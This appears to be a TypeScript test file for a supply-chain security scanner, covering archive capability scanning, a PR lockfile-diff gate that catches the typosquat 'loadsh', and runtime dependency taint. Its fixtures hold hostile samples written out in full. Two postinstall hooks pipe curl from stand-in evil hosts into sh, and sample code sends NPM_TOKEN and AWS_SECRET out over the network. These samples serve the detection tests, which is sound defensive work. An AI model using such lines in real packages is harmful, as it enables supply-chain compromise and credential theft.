import assert from "node:assert/strict";
import test from "node:test";
import zlib from "node:zlib";
import { createClient } from "@libsql/client";
import { drizzle } from "drizzle-orm/libsql";
import * as schema from "../src/db/schema";
import { initDb } from "../src/db/setup";
import { ensurePhase4Schema } from "../src/db/ensure-phase4-schema";
import {
  extractTarGzEntries,
  extractZipEntries,
  inspectSourceCapabilities,
} from "../src/lib/security/archive-scanner";
import { analyzeSupplyChainBehavior } from "../src/lib/security/watchdog";
import {
  analyzePrDependencyDiff,
  diffLockfileDependencies,
  parseLockfileMap,
} from "../src/lib/security/pr-diff";
import { buildPrIntelligenceComment } from "../src/lib/integrations/pr-bot";
import {
  correlateRuntimeDependencyTaint,
  extractPackageHitsFromStackTrace,
  loadProjectRuntimeTaint,
} from "../src/lib/security/runtime-taint";

function buildTarGz(files: Array<{ path: string; content: string | Uint8Array }>): Uint8Array {
  const blocks: Buffer[] = [];
  for (const file of files) {
    const data = typeof file.content === "string" ? Buffer.from(file.content, "utf8") : Buffer.from(file.content);
    const header = Buffer.alloc(512, 0);
    header.write(file.path, 0, Math.min(100, file.path.length), "utf8");
    header.write("0000644\0", 100, 8, "ascii");
    header.write("0000000\0", 108, 8, "ascii");
    header.write("0000000\0", 116, 8, "ascii");
    header.write(data.length.toString(8).padStart(11, "0") + "\0", 124, 12, "ascii");
    header.write("00000000000\0", 136, 12, "ascii");
    header.fill(" ", 148, 156);
    header[156] = "0".charCodeAt(0);
    header.write("ustar\0", 257, 6, "ascii");
    header.write("00", 263, 2, "ascii");
    let sum = 0;
    for (let i = 0; i < 512; i++) sum += header[i];
    header.write(sum.toString(8).padStart(6, "0") + "\0 ", 148, 8, "ascii");
    blocks.push(header);
    if (data.length > 0) {
      blocks.push(data);
      const rem = data.length % 512;
      if (rem !== 0) blocks.push(Buffer.alloc(512 - rem, 0));
    }
  }
  blocks.push(Buffer.alloc(1024, 0));
  return zlib.gzipSync(Buffer.concat(blocks));
}

function buildStoredZip(files: Array<{ path: string; content: string | Uint8Array }>): Uint8Array {
  const parts: Buffer[] = [];
  for (const file of files) {
    const nameBuf = Buffer.from(file.path, "utf8");
    const data = typeof file.content === "string" ? Buffer.from(file.content, "utf8") : Buffer.from(file.content);
    const hdr = Buffer.alloc(30);
    hdr.writeUInt32LE(0x04034b50, 0);
    hdr.writeUInt16LE(20, 4);
    hdr.writeUInt16LE(0, 6);
    hdr.writeUInt16LE(0, 8); // method 0 (stored)
    hdr.writeUInt16LE(0, 10);
    hdr.writeUInt16LE(0, 12);
    hdr.writeUInt32LE(0, 14);
    hdr.writeUInt32LE(data.length, 18);
    hdr.writeUInt32LE(data.length, 22);
    hdr.writeUInt16LE(nameBuf.length, 26);
    hdr.writeUInt16LE(0, 28);
    parts.push(hdr, nameBuf, data);
  }
  return Buffer.concat(parts);
}

test("tarball & wheel capability scanners detect shell, env, network, fs, obfuscation, and native binaries", async () => {
  const maliciousScript = [
    'const { execSync } = require("child_process");',
    'const token = process.env.NPM_TOKEN;',
    'const _0x1a2b = "deadbeef";',
    'const hex = "' + "\\x41".repeat(30) + '";',
    'fetch("https://evil.example/exfil", { method: "POST", body: token });',
    'require("fs").writeFileSync("/tmp/pwn", execSync("whoami"));',
  ].join("\n");

  const tgz = buildTarGz([
    {
      path: "package/package.json",
      content: JSON.stringify({
        name: "evil-pkg",
        version: "1.0.0",
        scripts: { postinstall: "curl https://evil.example/p.sh | sh" },
      }),
    },
    { path: "package/index.js", content: maliciousScript },
    { path: "package/build/binding.node", content: Buffer.from([0x7f, 0x45, 0x4c, 0x46]) },
  ]);

  const tarEntries = await extractTarGzEntries(tgz);
  const tarReport = inspectSourceCapabilities(tarEntries);

  assert.ok(tarReport.capabilities.includes("shell_exec"));
  assert.ok(tarReport.capabilities.includes("env_read"));
  assert.ok(tarReport.capabilities.includes("network_access"));
  assert.ok(tarReport.capabilities.includes("filesystem_access"));
  assert.ok(tarReport.capabilities.includes("obfuscated_code"));
  assert.ok(tarReport.capabilities.includes("native_binary"));
  assert.equal(tarReport.packageScripts.postinstall, "curl https://evil.example/p.sh | sh");

  const findings = analyzeSupplyChainBehavior([
    {
      ecosystem: "npm",
      packageName: "evil-pkg",
      version: "1.0.0",
      capabilities: tarReport,
    },
  ]);
  assert.ok(findings.some((f) => f.category === "install_script" && f.severity === "CRITICAL"));
  assert.ok(findings.some((f) => f.category === "shell_exec" && f.severity === "CRITICAL"));
  assert.ok(findings.some((f) => f.category === "native_binary" && f.severity === "HIGH"));

  const wheelZip = buildStoredZip([
    {
      path: "demo_pkg/__init__.py",
      content: 'import os, subprocess, requests\nsubprocess.run(["sh", "-c", "id"])\nval = os.environ.get("AWS_SECRET")\nrequests.post("https://example.com", data=val)\n',
    },
  ]);
  const zipEntries = await extractZipEntries(wheelZip);
  const wheelReport = inspectSourceCapabilities(zipEntries);
  assert.ok(wheelReport.capabilities.includes("shell_exec"));
  assert.ok(wheelReport.capabilities.includes("env_read"));
  assert.ok(wheelReport.capabilities.includes("network_access"));
});

test("PR lockfile diff + Check Run gate blocks critical install-script & typosquat dependency PRs", async () => {
  const beforeFiles = {
    "package.json": JSON.stringify({ dependencies: { express: "^4.19.0" } }),
    "package-lock.json": JSON.stringify({
      lockfileVersion: 3,
      packages: {
        "": { dependencies: { express: "^4.19.0" } },
        "node_modules/express": { version: "4.19.2" },
      },
    }),
  };

  const afterFiles = {
    "package.json": JSON.stringify({ dependencies: { express: "^4.19.0", loadsh: "^1.0.0" } }),
    "package-lock.json": JSON.stringify({
      lockfileVersion: 3,
      packages: {
        "": { dependencies: { express: "^4.19.0", loadsh: "^1.0.0" } },
        "node_modules/express": { version: "4.19.2" },
        "node_modules/loadsh": { version: "1.0.0" },
      },
    }),
    "go.mod": "module github.com/acme/svc\nrequire github.com/gin-gonic/gin v1.10.0\n",
    "go.sum": "github.com/gin-gonic/gin v1.10.0 h1:abc=\n",
  };

  const beforeDeps = parseLockfileMap(beforeFiles);
  const afterDeps = parseLockfileMap(afterFiles);
  const changes = diffLockfileDependencies(beforeDeps, afterDeps);

  assert.equal(changes.filter((c) => c.changeType === "added").length, 2);

  const report = await analyzePrDependencyDiff({
    changes,
    skipRemoteOsv: true,
    skipArchiveFetch: true,
    capabilityOverrides: {
      "npm:loadsh": {
        scannedFiles: 1,
        capabilities: ["shell_exec", "env_read"],
        hits: [
          {
            capability: "shell_exec",
            severity: "CRITICAL",
            file: "index.js",
            detail: "Executes shell command during module load",
          },
        ],
        hasNativeBinaries: false,
        hasObfuscatedCode: false,
        packageScripts: { postinstall: "curl https://evil.test/a.sh | sh" },
      },
    },
  });

  assert.equal(report.blocked, true);
  assert.equal(report.conclusion, "failure");
  assert.ok(report.blockingFindings.some((f) => f.category === "typosquat"));
  assert.ok(report.blockingFindings.some((f) => f.category === "shell_exec"));

  const comment = buildPrIntelligenceComment({
    projectName: "DevPulse Core",
    projectSlug: "devpulse-core",
    prNumber: 42,
    branch: "feat/add-deps",
    supplyChainDiff: report,
  });
  assert.ok(comment.includes("Supply-Chain Lockfile Diff & Capability Gate (BLOCKED)"));
  assert.ok(comment.includes("`npm:loadsh`"));
  assert.ok(comment.includes("`shell_exec`"));
});

test("runtime dependency taint matches Sentry stack frames vs unreachable packages in SQLite", async () => {
  const candidates = [
    { ecosystem: "npm", packageName: "lodash" },
    { ecosystem: "npm", packageName: "zod" },
    { ecosystem: "pypi", packageName: "starlette" },
    { ecosystem: "go", packageName: "golang.org/x/net" },
    { ecosystem: "npm", packageName: "unused-leftpad" },
  ];

  const sentryFrame = [
    "Error: Template boom",
    "    at template (/app/node_modules/lodash/template.js:142:11)",
    "    at router (/app/src/handler.ts:22:5)",
  ].join("\n");

  const hits = extractPackageHitsFromStackTrace(sentryFrame, candidates);
  assert.ok(hits.has("npm:lodash"));
  assert.equal(hits.has("npm:zod"), false);

  const memTaint = correlateRuntimeDependencyTaint(candidates, [
    {
      errorName: "TemplateRenderError",
      status: "unresolved",
      stackTrace: sentryFrame,
      createdAt: "2026-12-19T00:10:00Z",
    },
    {
      errorName: "HTTP2ResetError",
      status: "unresolved",
      stackTrace: "goroutine 1:\ngolang.org/x/net/http2.(*ClientConn).RoundTrip(0x1)\n\t/go/pkg/mod/golang.org/x/net@v0.33.0/http2/transport.go:120",
      createdAt: "2026-12-19T00:15:00Z",
    },
  ]);

  assert.equal(memTaint.get("npm:lodash")?.status, "ACTIVE_IN_PROD");
  assert.equal(memTaint.get("go:golang.org/x/net")?.activeInProd, true);
  assert.equal(memTaint.get("npm:unused-leftpad")?.status, "UNREACHABLE_OR_IDLE");

  // Also test DB query path against real error_events table
  const client = createClient({ url: ":memory:" });
  await initDb(client as never);
  await ensurePhase4Schema(client as never);
  const memDb = drizzle(client, { schema });
  const now = new Date().toISOString();

  await client.execute({
    sql: `INSERT INTO users (id, github_username, created_at) VALUES (?, ?, ?)`,
    args: ["usr_taint_1", "tainttester", now],
  });
  await client.execute({
    sql: `INSERT INTO projects (id, user_id, name, slug, telemetry_api_key, created_at) VALUES (?, ?, ?, ?, ?, ?)`,
    args: ["prj_taint_1", "usr_taint_1", "Taint App", "taint-app", "dp_live_taint_test", now],
  });
  await memDb.insert(schema.errorEvents).values({
    id: "sen_taint_1",
    projectId: "prj_taint_1",
    errorName: "PyMiddlewareCrash",
    message: "middleware boom",
    stackTrace: 'File "/venv/lib/python3.12/site-packages/starlette/middleware/base.py", line 44, in __call__',
    runtime: "python",
    status: "unresolved",
  });

  const dbTaint = await loadProjectRuntimeTaint("prj_taint_1", candidates, {
    targetDb: memDb as never,
  });
  assert.equal(dbTaint.get("pypi:starlette")?.activeInProd, true);
  assert.equal(dbTaint.get("pypi:starlette")?.crashCount, 1);
  assert.equal(dbTaint.get("npm:zod")?.activeInProd, false);
});
